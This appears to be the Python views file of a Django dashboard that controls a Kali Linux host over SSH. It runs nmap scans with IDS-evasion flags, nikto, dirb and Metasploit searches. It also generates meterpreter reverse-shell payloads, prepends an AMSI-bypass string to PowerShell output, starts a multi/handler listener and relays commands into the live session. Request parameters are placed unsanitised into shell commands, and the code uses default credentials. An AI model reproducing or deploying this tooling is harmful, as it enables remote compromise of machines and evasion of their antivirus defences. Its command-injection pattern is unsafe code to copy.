import os
import subprocess
import re
import paramiko
from django.shortcuts import render
from django.http import JsonResponse

def index(request):
    return render(request, 'dashboard/index.html')

def scan_network(request):
    network = request.GET.get('network', '192.168.1.0/24')
    
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1') 
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')
    
    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        # Escaneo rápido: -sn (Ping scan), -n (No DNS resolution para velocidad)
        # Añadimos --max-rtt-timeout para evitar esperas eternas en hosts muertos
        command = f"nmap -sn -n --max-rtt-timeout 100ms {network}"
        stdin, stdout, stderr = client.exec_command(command)
        
        output = stdout.read().decode('utf-8')
        error_output = stderr.read().decode('utf-8')
        client.close()
        
        if error_output and not output:
             return JsonResponse({'status': 'error', 'message': f'Nmap Error: {error_output}'}, status=500)

        # Extraer IPs (formato: Nmap scan report for 192.168.1.1)
        ips = re.findall(r'Nmap scan report for (\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})', output)
        
        # Eliminar posibles duplicados y ordenar
        results = sorted(list(set(ips)))
        
        return JsonResponse({'status': 'success', 'results': results})
    except Exception as e:
        import traceback
        print(traceback.format_exc()) # Esto saldrá en la consola del usuario
        return JsonResponse({'status': 'error', 'message': f'Error SSH/Nmap: {str(e)}'}, status=500)

def scan_ports_kali(request):
    target_ip = request.GET.get('ip', '127.0.0.1')
    target_ports = request.GET.get('ports', '')
    scan_type = request.GET.get('type', 'quick')
    is_deep = request.GET.get('deep') == 'true'
    
    # Evasion parameters
    frag = request.GET.get('frag') == 'true'
    dns = request.GET.get('dns') == 'true'
    decoy = request.GET.get('decoy') == 'true'

    # Artillery parameters
    aggressive = request.GET.get('aggressive') == 'true'
    noping = request.GET.get('noping') == 'true'
    osdetect = request.GET.get('osdetect') == 'true'
    timing = request.GET.get('timing', '3')
    
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1') 
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    # Mapeo de tipos de escaneo a flags de Nmap
    scan_flags = {
        'quick': '-F',
        'syn': '-sS',
        'connect': '-sT',
        'udp': '-sU',
        'xmas': '-sX',
        'fin': '-sF',
        'null': '-sN',
        'ack': '-sA'
    }
    
    flag = scan_flags.get(scan_type, '-F')
    
    # Construir flags adicionales
    extra_flags = f" -T{timing}"
    if target_ports:
        # Soporta tanto '-' (shorthand), '80,443' (lista) o '-p-' (completo)
        if target_ports == '-':
            extra_flags += " -p-"
        elif target_ports.startswith('-p'):
            extra_flags += f" {target_ports}"
        else:
            extra_flags += f" -p{target_ports}"
        
    if frag: extra_flags += " -f"
    if dns: extra_flags += " --source-port 53"
    if decoy: extra_flags += " -D RND:10"
    if aggressive: extra_flags += " -A"
    if noping: extra_flags += " -Pn"
    if osdetect: extra_flags += " -O"

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        # Necesitamos sudo para la mayoría de estos escaneos. Usamos echo para pasar el password si es necesario.
        # En Nmap, -sV añade detección de versiones.
        base_cmd = f"sudo -S nmap {flag}{extra_flags}"
        if is_deep:
            command = f"echo {ssh_pass} | {base_cmd} -sV --script=vuln {target_ip}"
        else:
            command = f"echo {ssh_pass} | {base_cmd} {target_ip}"
            
        stdin, stdout, stderr = client.exec_command(command)
        
        output = stdout.read().decode('utf-8')
        client.close()

        # Análisis de los resultados para generar "Insights"
        insights = []
        
        # 1. Parsear vulnerabilidades detectadas por scripts (NSE)
        # Buscar patrones como: | vuln-id: 
        vuln_scripts = re.findall(r"\|\s+(\S+):\s+([\s\S]+?)(?=\n\||_)", output)
        for vuln_id, vuln_desc in vuln_scripts:
            insights.append({
                'port': 'VULN',
                'service': vuln_id,
                'risk': 'Crítico' if 'exploit' in vuln_desc.lower() or 'vulnerable' in vuln_desc.lower() else 'Medio',
                'report': vuln_desc.strip().split('\n')[0] # Solo la primera línea para el resumen
            })

        # 2. Parsear puertos abiertos (mantener lógica existente)
        port_info = {
            '21': {'name': 'FTP', 'risk': 'Alto', 'desc': 'Transferencia de archivos sin cifrar. Susceptible a interceptación.'},
            '22': {'name': 'SSH', 'risk': 'Bajo', 'desc': 'Acceso remoto seguro. Asegúrate de usar contraseñas fuertes o llaves.'},
            '23': {'name': 'Telnet', 'risk': 'Crítico', 'desc': 'Comunicación totalmente insegura. ¡Debería cerrarse inmediatamente!'},
            '25': {'name': 'SMTP', 'risk': 'Medio', 'desc': 'Servicio de correo. Puede ser usado para relaying de spam si está mal configurado.'},
            '53': {'name': 'DNS', 'risk': 'Bajo', 'desc': 'Resolución de nombres. Necesario pero puede ser usado para ataques DoS.'},
            '80': {'name': 'HTTP', 'risk': 'Medio', 'desc': 'Servidor Web sin cifrar. Podría exponer paneles de administración.'},
            '443': {'name': 'HTTPS', 'risk': 'Bajo', 'desc': 'Servidor Web cifrado. Configuración estándar segura.'},
            '445': {'name': 'SMB', 'risk': 'Alto', 'desc': 'Compartición de archivos Windows. Frecuentemente blanco de exploits y ransomware.'},
            '3389': {'name': 'RDP', 'risk': 'Alto', 'desc': 'Escritorio remoto de Windows. Objetivo común para ataques de fuerza bruta.'},
        }

        # Regex para capturar líneas: 80/tcp open http
        lines = re.findall(r'(\d+)/tcp\s+open\s+(\S+)', output)
        for port, service in lines:
            if not any(i['port'] == port for i in insights): # Evitar duplicados si el script ya lo marcó
                if port in port_info:
                    info = port_info[port]
                    insights.append({
                        'port': port,
                        'service': info['name'],
                        'risk': info['risk'],
                        'report': info['desc']
                    })
                else:
                    insights.append({
                        'port': port,
                        'service': service,
                        'risk': 'Info',
                        'report': f'Puerto abierto detectado ejecutando el servicio {service}.'
                    })

        return JsonResponse({'status': 'success', 'output': output, 'insights': insights})
    except Exception as e:
        return JsonResponse({'status': 'error', 'message': f'Error de conexión SSH: {str(e)}'}, status=500)

def audit_web_kali(request):
    target = request.GET.get('target', '127.0.0.1')
    
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1') 
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        # Ejecutar Nikto
        command = f"nikto -h {target}"
        stdin, stdout, stderr = client.exec_command(command)
        
        output = stdout.read().decode('utf-8')
        client.close()

        # Análisis mejorado de Nikto
        insights = []
        
        # Diccionario de interpretación
        vulnerabilities_db = {
            'X-Frame-Options': {
                'level': 'Bajo',
                'desc': 'Falta el encabezado para prevenir Clickjacking. Un atacante podría intentar "enmascarar" tu web dentro de otra para engañar al usuario.'
            },
            'X-XSS-Protection': {
                'level': 'Bajo',
                'desc': 'Falta una protección básica del navegador contra ataques XSS. No es crítico por sí solo, pero es una capa menos de defensa.'
            },
            'X-Content-Type-Options': {
                'level': 'Bajo',
                'desc': 'Falta la protección contra "MIME Sniffing". Evita que el navegador interprete archivos de forma incorrecta (ej. ejecutar un .txt como .js).'
            },
            'outdated': {
                'level': 'Medio/Alto',
                'desc': 'El software detectado está obsoleto. Es muy probable que existan exploits públicos para esta versión específica.'
            },
            'directory found': {
                'level': 'Medio',
                'desc': 'Se ha encontrado un directorio sensible expuesto. Podría contener paneles de administración o archivos de configuración.'
            },
            'Server:': {
                'level': 'Info',
                'desc': 'El servidor está revelando su marca y versión exacta. Esta información ayuda a los atacantes a buscar fallos específicos.'
            },
            'phpMyAdmin': {
                'level': 'Alto',
                'desc': 'Panel de administración de base de datos expuesto. Es un objetivo prioritario para ataques de fuerza bruta.'
            },
            'config': {
                'level': 'Crítico',
                'desc': 'Posible archivo de configuración expuesto. ¡Podría contener contraseñas o claves de API!'
            }
        }

        findings = re.findall(r"\+\s+([\s\S]+?)(?=\n\+|$)", output)
        for finding in findings:
            finding_text = finding.strip()
            
            # Intentar clasificar
            matched = False
            for key, info in vulnerabilities_db.items():
                if key.lower() in finding_text.lower():
                    insights.append({
                        'report': finding_text,
                        'level': info['level'],
                        'explanation': info['desc']
                    })
                    matched = True
                    break
            
            if not matched:
                insights.append({
                    'report': finding_text,
                    'level': 'Pendiente',
                    'explanation': 'Hallazgo no clasificado automáticamente. Se recomienda revisión manual.'
                })

        return JsonResponse({'status': 'success', 'output': output, 'insights': insights})
    except Exception as e:
        return JsonResponse({'status': 'error', 'message': f'Error de conexión SSH: {str(e)}'}, status=500)

def dir_enum_kali(request):
    target = request.GET.get('target', '127.0.0.1')
    
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1') 
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        # Ejecutar Dirb (usamos un timeout más largo por ser fuerza bruta)
        command = f"dirb {target} -z 10" # -z 10 añade un pequeño delay para no ser tan agresivo
        stdin, stdout, stderr = client.exec_command(command)
        
        output = stdout.read().decode('utf-8')
        client.close()

        # Extraer directorios encontrados (líneas que contienen "DIRECTORY")
        results = re.findall(r"==>\s+DIRECTORY:\s+(\S+)", output)
        # También archivos (líneas que contienen "+ http...")
        files = re.findall(r"\+\s+(http\S+)", output)
        
        all_results = sorted(list(set(results + files)))

        return JsonResponse({'status': 'success', 'output': output, 'results': all_results})
    except Exception as e:
        return JsonResponse({'status': 'error', 'message': f'Error de conexión SSH: {str(e)}'}, status=500)

def msf_search_kali(request):
    query = request.GET.get('query', '')
    
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1') 
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    if not query:
        return JsonResponse({'status': 'error', 'message': 'Búsqueda vacía'}, status=400)

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=15)
        
        # Ejecutar Metasploit Search
        command = f"msfconsole -q -x 'search {query}; exit'"
        stdin, stdout, stderr = client.exec_command(command)
        
        output = stdout.read().decode('utf-8')
        client.close()

        # Parsear módulos
        modules = []
        matches = re.findall(r"\d+\s+(\S+)\s+(\d{4}-\d{2}-\d{2})\s+(\S+)\s+(\S+)\s+(.+)", output)
        for path, date, rank, check, name in matches:
            modules.append({
                'path': path,
                'rank': rank,
                'check': check,
                'name': name.strip()
            })

        return JsonResponse({'status': 'success', 'output': output, 'modules': modules})
    except Exception as e:
        return JsonResponse({'status': 'error', 'message': f'Error de conexión Metasploit: {str(e)}'}, status=500)

def generate_payload_kali(request):
    lhost = request.GET.get('lhost')
    lport = request.GET.get('lport', '4444')
    fmt = request.GET.get('format', 'exe')
    arch = request.GET.get('arch', 'x86')

    if not lhost:
        return JsonResponse({'status': 'error', 'message': 'LHOST is required'}, status=400)

    ssh_host = os.getenv('SSH_HOST', '127.0.0.1')
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    # Payload mapping
    if arch == 'x64':
        payload = "windows/x64/meterpreter/reverse_tcp"
    else:
        payload = "windows/meterpreter/reverse_tcp"

    # Override for specific formats
    if fmt == 'elf':
        payload = "linux/x86/meterpreter/reverse_tcp"
    elif fmt == 'apk':
        payload = "android/meterpreter/reverse_tcp"
    
    # msfvenom formats
    # Use 'psh-reflection' for PowerShell to improve stealth
    venom_fmt = fmt
    if fmt == 'ps1':
        venom_fmt = 'psh-reflection'

    import time
    filename = f"payload_{int(time.time())}.{fmt}"
    
    # Comando msfvenom
    # Guardamos en /tmp para que sea fácil de encontrar
    command = f"msfvenom -p {payload} LHOST={lhost} LPORT={lport} -f {venom_fmt} -o /tmp/{filename}"

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        stdin, stdout, stderr = client.exec_command(command)
        
        output = stdout.read().decode('utf-8')
        err_output = stderr.read().decode('utf-8')
        
        # msfvenom suele enviar el progreso a stderr
        combined_output = output + err_output
        
        if "Saved as" in combined_output:
            # Leer el archivo generado para obtener el contenido (vía SSH)
            stdin, stdout, stderr = client.exec_command(f"cat /tmp/{filename}")
            raw_content = stdout.read()
            
            # Si es PowerShell, inyectamos un Bypass de AMSI básico
            if fmt == 'ps1':
                # Bypass simple: parchear AmsiScanBuffer en memoria (técnica clásica)
                amsi_bypass = b'[Ref].Assembly.GetType(\'System.Management.Automation.Amsi\' + \'Utils\').GetField(\'amsiInitFa\' + \'iled\',\'NonPublic,Static\').SetValue($null,$true); '
                raw_content = amsi_bypass + raw_content

            # Convertir a base64 para el transporte
            import base64
            b64_content = base64.b64encode(raw_content).decode('utf-8')
            
            client.close()
            return JsonResponse({
                'status': 'success', 
                'output': combined_output,
                'filename': filename,
                'base64': b64_content
            })
        else:
             client.close()
             return JsonResponse({'status': 'error', 'message': combined_output or 'Unknown error during msfvenom execution'})
             
    except Exception as e:
        # En caso de excepción, intentar cerrar el cliente si existe
        try:
            client.close()
        except:
            pass
        return JsonResponse({'status': 'error', 'message': str(e)}, status=500)

def start_listener_kali(request):
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1')
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    arch = request.GET.get('arch', 'x86')
    payload = "windows/x64/meterpreter/reverse_tcp" if arch == 'x64' else "windows/meterpreter/reverse_tcp"

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        # 1. Clean up
        client.exec_command(f"echo {ssh_pass} | sudo -S fuser -k 4444/tcp")
        client.exec_command("screen -S msf_terminal -X quit")
        client.exec_command("rm -f /tmp/msf_output.txt")
        
        # 2. Open Firewall
        client.exec_command(f"echo {ssh_pass} | sudo -S ufw allow 4444/tcp")
        client.exec_command(f"echo {ssh_pass} | sudo -S iptables -I INPUT -p tcp --dport 4444 -j ACCEPT")
        
        # 3. Start MSF interactively in screen
        # Using script -f to capture output without buffering
        # We start msfconsole and leave it open
        start_cmd = f"screen -dmS msf_terminal script -f -q -c 'msfconsole -q' /tmp/msf_output.txt"
        client.exec_command(start_cmd)
        
        # 4. Wait for it to load and stuff commands (emulating typing)
        import time
        time.sleep(5)
        
        custom_cmds = request.GET.get('cmds', '')
        if custom_cmds:
            setup_cmds = custom_cmds.replace('\\n', '\n')
            if not setup_cmds.endswith('\n'):
                setup_cmds += '\n'
        else:
            setup_cmds = (
                f"use exploit/multi/handler\n"
                f"set payload {payload}\n"
                f"set LHOST {ssh_host}\n"
                f"set LPORT 4444\n"
                f"exploit\n"
            )
        
        # Stuff commands into the screen session
        safe_setup_cmds = setup_cmds.replace("'", "'\\''")
        client.exec_command(f"screen -S msf_terminal -p 0 -X stuff '{safe_setup_cmds}'")
        
        client.close()
        return JsonResponse({'status': 'success'})
    except Exception as e:
        return JsonResponse({'status': 'error', 'message': str(e)}, status=500)

def get_terminal_output(request):
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1')
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        # Cat the whole log and take last 100 lines
        stdin, stdout, stderr = client.exec_command("cat /tmp/msf_output.txt | tail -c 10000") # Take last 10KB
        output = stdout.read().decode('utf-8', errors='ignore')

        strip_ansi = request.GET.get('strip_ansi', 'true') == 'true'
        if strip_ansi:
            # Strip ANSI codes for clean display
            ansi_escape = re.compile(r'\x1B(?:[@-Z\\-_]|\[[0-?]*[ -/]*[@-~])')
            output = ansi_escape.sub('', output)
        
        output = output.replace('\r', '')
        
        output = output.strip()

        client.close()
        return JsonResponse({'status': 'success', 'output': output})
    except Exception as e:
        return JsonResponse({'status': 'error', 'message': str(e)})

def send_terminal_command(request):
    cmd = request.GET.get('command', '')
    if not cmd:
         return JsonResponse({'status': 'error', 'message': 'No command'})

    ssh_host = os.getenv('SSH_HOST', '127.0.0.1')
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        # We use a more "violent" stuff to ensure it hits the buffer
        # Also, if it's a Meterpreter command, it might need a small delay or retry
        # We escape single quotes for the screen command
        safe_cmd = cmd.replace("'", "'\\''")
        full_cmd = f"screen -S msf_terminal -p 0 -X stuff '{safe_cmd}\n'"
        client.exec_command(full_cmd)
        
        client.close()
        return JsonResponse({'status': 'success'})
    except Exception as e:
        return JsonResponse({'status': 'error', 'message': str(e)})

def stop_listener(request):
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1')
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')
    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass)
        client.exec_command("screen -S msf_terminal -X quit")
        client.close()
        return JsonResponse({'status': 'success'})
    except:
        return JsonResponse({'status': 'error'})

def get_kali_ip_kali(request):
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1')
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        # Intentar obtener la IP de la interfaz que tiene la ruta por defecto
        # ip route get 1.1.1.1 | grep -oP 'src \K\S+'
        stdin, stdout, stderr = client.exec_command("ip route get 1.1.1.1 | grep -oP 'src \\K\\S+'")
        ip = stdout.read().decode().strip()
        
        if not ip:
            # Fallback a hostname -I
            stdin, stdout, stderr = client.exec_command("hostname -I | awk '{print $1}'")
            ip = stdout.read().decode().strip()
        client.close()
        return JsonResponse({'status': 'success', 'ip': ip})
    except Exception as e:
        return JsonResponse({'status': 'error', 'message': str(e)})

def check_firewall_kali(request):
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1')
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        # Comprobar UFW
        stdin, stdout, stderr = client.exec_command("sudo ufw status")
        ufw_out = stdout.read().decode().strip()
        
        # Comprobar iptables (resumen)
        stdin, stdout, stderr = client.exec_command("sudo iptables -L -n | grep -i DROP")
        iptables_out = stdout.read().decode().strip()

        client.close()
        return JsonResponse({
            'status': 'success', 
            'ufw': ufw_out or "UFW no configurado o inactivo",
            'iptables_block': "Se detectaron reglas DROP" if iptables_out else "No se detectaron reglas DROP evidentes"
        })
    except Exception as e:
        return JsonResponse({'status': 'error', 'message': str(e)})

def check_kali_port(request):
    ssh_host = os.getenv('SSH_HOST', '127.0.0.1')
    ssh_port = int(os.getenv('SSH_PORT', 2222))
    ssh_user = os.getenv('SSH_USER', 'kali')
    ssh_pass = os.getenv('SSH_PASS', 'kali')

    try:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ssh_host, port=ssh_port, username=ssh_user, password=ssh_pass, timeout=10)
        
        # Comprobar si hay algo escuchando en el 4444
        stdin, stdout, stderr = client.exec_command("netstat -tuln | grep 4444")
        netstat_out = stdout.read().decode().strip()
        
        client.close()
        return JsonResponse({
            'status': 'success', 
            'listening': True if netstat_out else False,
            'details': netstat_out or "Nada escuchando en el puerto 4444"
        })
    except Exception as e:
        return JsonResponse({'status': 'error', 'message': str(e)})
